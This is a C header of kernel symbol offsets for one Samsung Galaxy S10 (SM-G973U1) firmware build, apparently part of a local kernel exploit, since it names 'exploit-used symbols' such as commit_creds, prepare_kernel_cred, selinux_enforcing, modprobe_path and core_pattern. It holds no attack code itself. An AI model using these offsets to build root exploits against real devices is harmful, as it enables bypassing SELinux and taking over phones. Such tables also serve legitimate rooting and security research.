/*
 * offsets_s10_g973u1ueu9ixj1.h
 *
 * Samsung Galaxy S10 SM-G973U1 (beyond1qlteue), build G973U1UEU9IXJ1
 * Kernel: Linux 4.14.190-25741239-abG973U1UEU9IXJ1 #2 SMP PREEMPT Thu Oct 3 21:15:48 KST 2024
 * Toolchain: clang version 10.0.7 for Android NDK
 *
 * Symbols below were extracted from the stock kernel Image in the matching
 * AP_G973U1UEU9IXJ1 boot.img.lz4. The kernel config, exploit-used symbols,
 * task layout, and perf windows match G973U1UEU9IXE1; this build has not been
 * tested on a phone. Values are build-specific.
 */
#ifndef OFFSETS_S10_G973U1UEU9IXJ1_H
#define OFFSETS_S10_G973U1UEU9IXJ1_H

#define S10J_MODEL "SM-G973U1"
#define S10J_BUILD "G973U1UEU9IXJ1"
#define S10J_KERNEL_RELEASE "4.14.190-25741239-abG973U1UEU9IXJ1"

/* link-time kernel VA base */
#define S10J_LINK_STEXT              UINT64_C(0xffffff8008080000)
#define S10J_LINK_TEXT               UINT64_C(0xffffff8008080000)

/* core symbols (nm vmlinux) */
#define S10J_LINK_INIT_TASK          UINT64_C(0xffffff800aa29780)
#define S10J_LINK_INIT_CRED          UINT64_C(0xffffff800a2950d0)
#define S10J_LINK_INIT_MM            UINT64_C(0xffffff800aa5be00)
#define S10J_LINK_INIT_NSPROXY       UINT64_C(0xffffff800aa38cf8)
#define S10J_LINK_SWAPPER_PGD        UINT64_C(0xffffff800a29a000)
#define S10J_LINK_EMPTY_ZERO_PAGE    UINT64_C(0xffffff800a292000)
#define S10J_LINK_MEMSTART_ADDR      UINT64_C(0xffffff800a27e218)
#define S10J_LINK_KIMAGE_VOFFSET     UINT64_C(0xffffff800a27e228)
#define S10J_LINK_TASKLIST_LOCK      UINT64_C(0xffffff800aa05080)
#define S10J_LINK_SELINUX_ENFORCING  UINT64_C(0xffffff800ae53ce8)
#define S10J_LINK_SELINUX_STATE      UINT64_C(0xffffff800ae53cc8)
#define S10J_LINK_SECURITY_HOOK_HEADS UINT64_C(0xffffff800a27e850)

/* syscall/cred helpers */
#define S10J_LINK_COMMIT_CREDS       UINT64_C(0xffffff80080de6d4)
#define S10J_LINK_PREPARE_KERNEL_CRED UINT64_C(0xffffff80080dee5c)

/* fops/ashmem/configfs */
#define S10J_LINK_CONFIGFS_READ_FILE UINT64_C(0xffffff800833e7c4)
#define S10J_LINK_CONFIGFS_WRITE_BIN_FILE UINT64_C(0xffffff800833ecc4)
#define S10J_LINK_NOOP_LLSEEK        UINT64_C(0xffffff800828b474)
#define S10J_LINK_ASHMEM_IOCTL       UINT64_C(0xffffff80090c6684)
#define S10J_LINK_COMPAT_ASHMEM_IOCTL UINT64_C(0xffffff80090c6edc)
#define S10J_LINK_ASHMEM_MMAP        UINT64_C(0xffffff80090c6f34)
#define S10J_LINK_ASHMEM_OPEN        UINT64_C(0xffffff80090c70a4)
#define S10J_LINK_ASHMEM_FOPS        UINT64_C(0xffffff8009a4cb78)
#define S10J_LINK_ASHMEM_MISC        UINT64_C(0xffffff800ac3b038)
#define S10J_LINK_ANON_PIPE_BUF_OPS  UINT64_C(0xffffff8009821680)
#define S10J_LINK_MODPROBE_PATH      UINT64_C(0xffffff800aa393c0)
#define S10J_LINK_CORE_PATTERN       UINT64_C(0xffffff800aa66120)
#define S10J_LINK_ROOT_TASK_GROUP    UINT64_C(0xffffff800ad74e80)

/* perf/tracefs symbols (windows are derived in target.c) */
#define S10J_LINK_VFS_READ           UINT64_C(0xffffff800828bad4)
#define S10J_LINK_COPY_PAGE_TO_ITER  UINT64_C(0xffffff8008561f7c)
#define S10J_LINK_RB_INSERT_COLOR    UINT64_C(0xffffff8009780864)

#endif /* OFFSETS_S10_G973U1UEU9IXJ1_H */
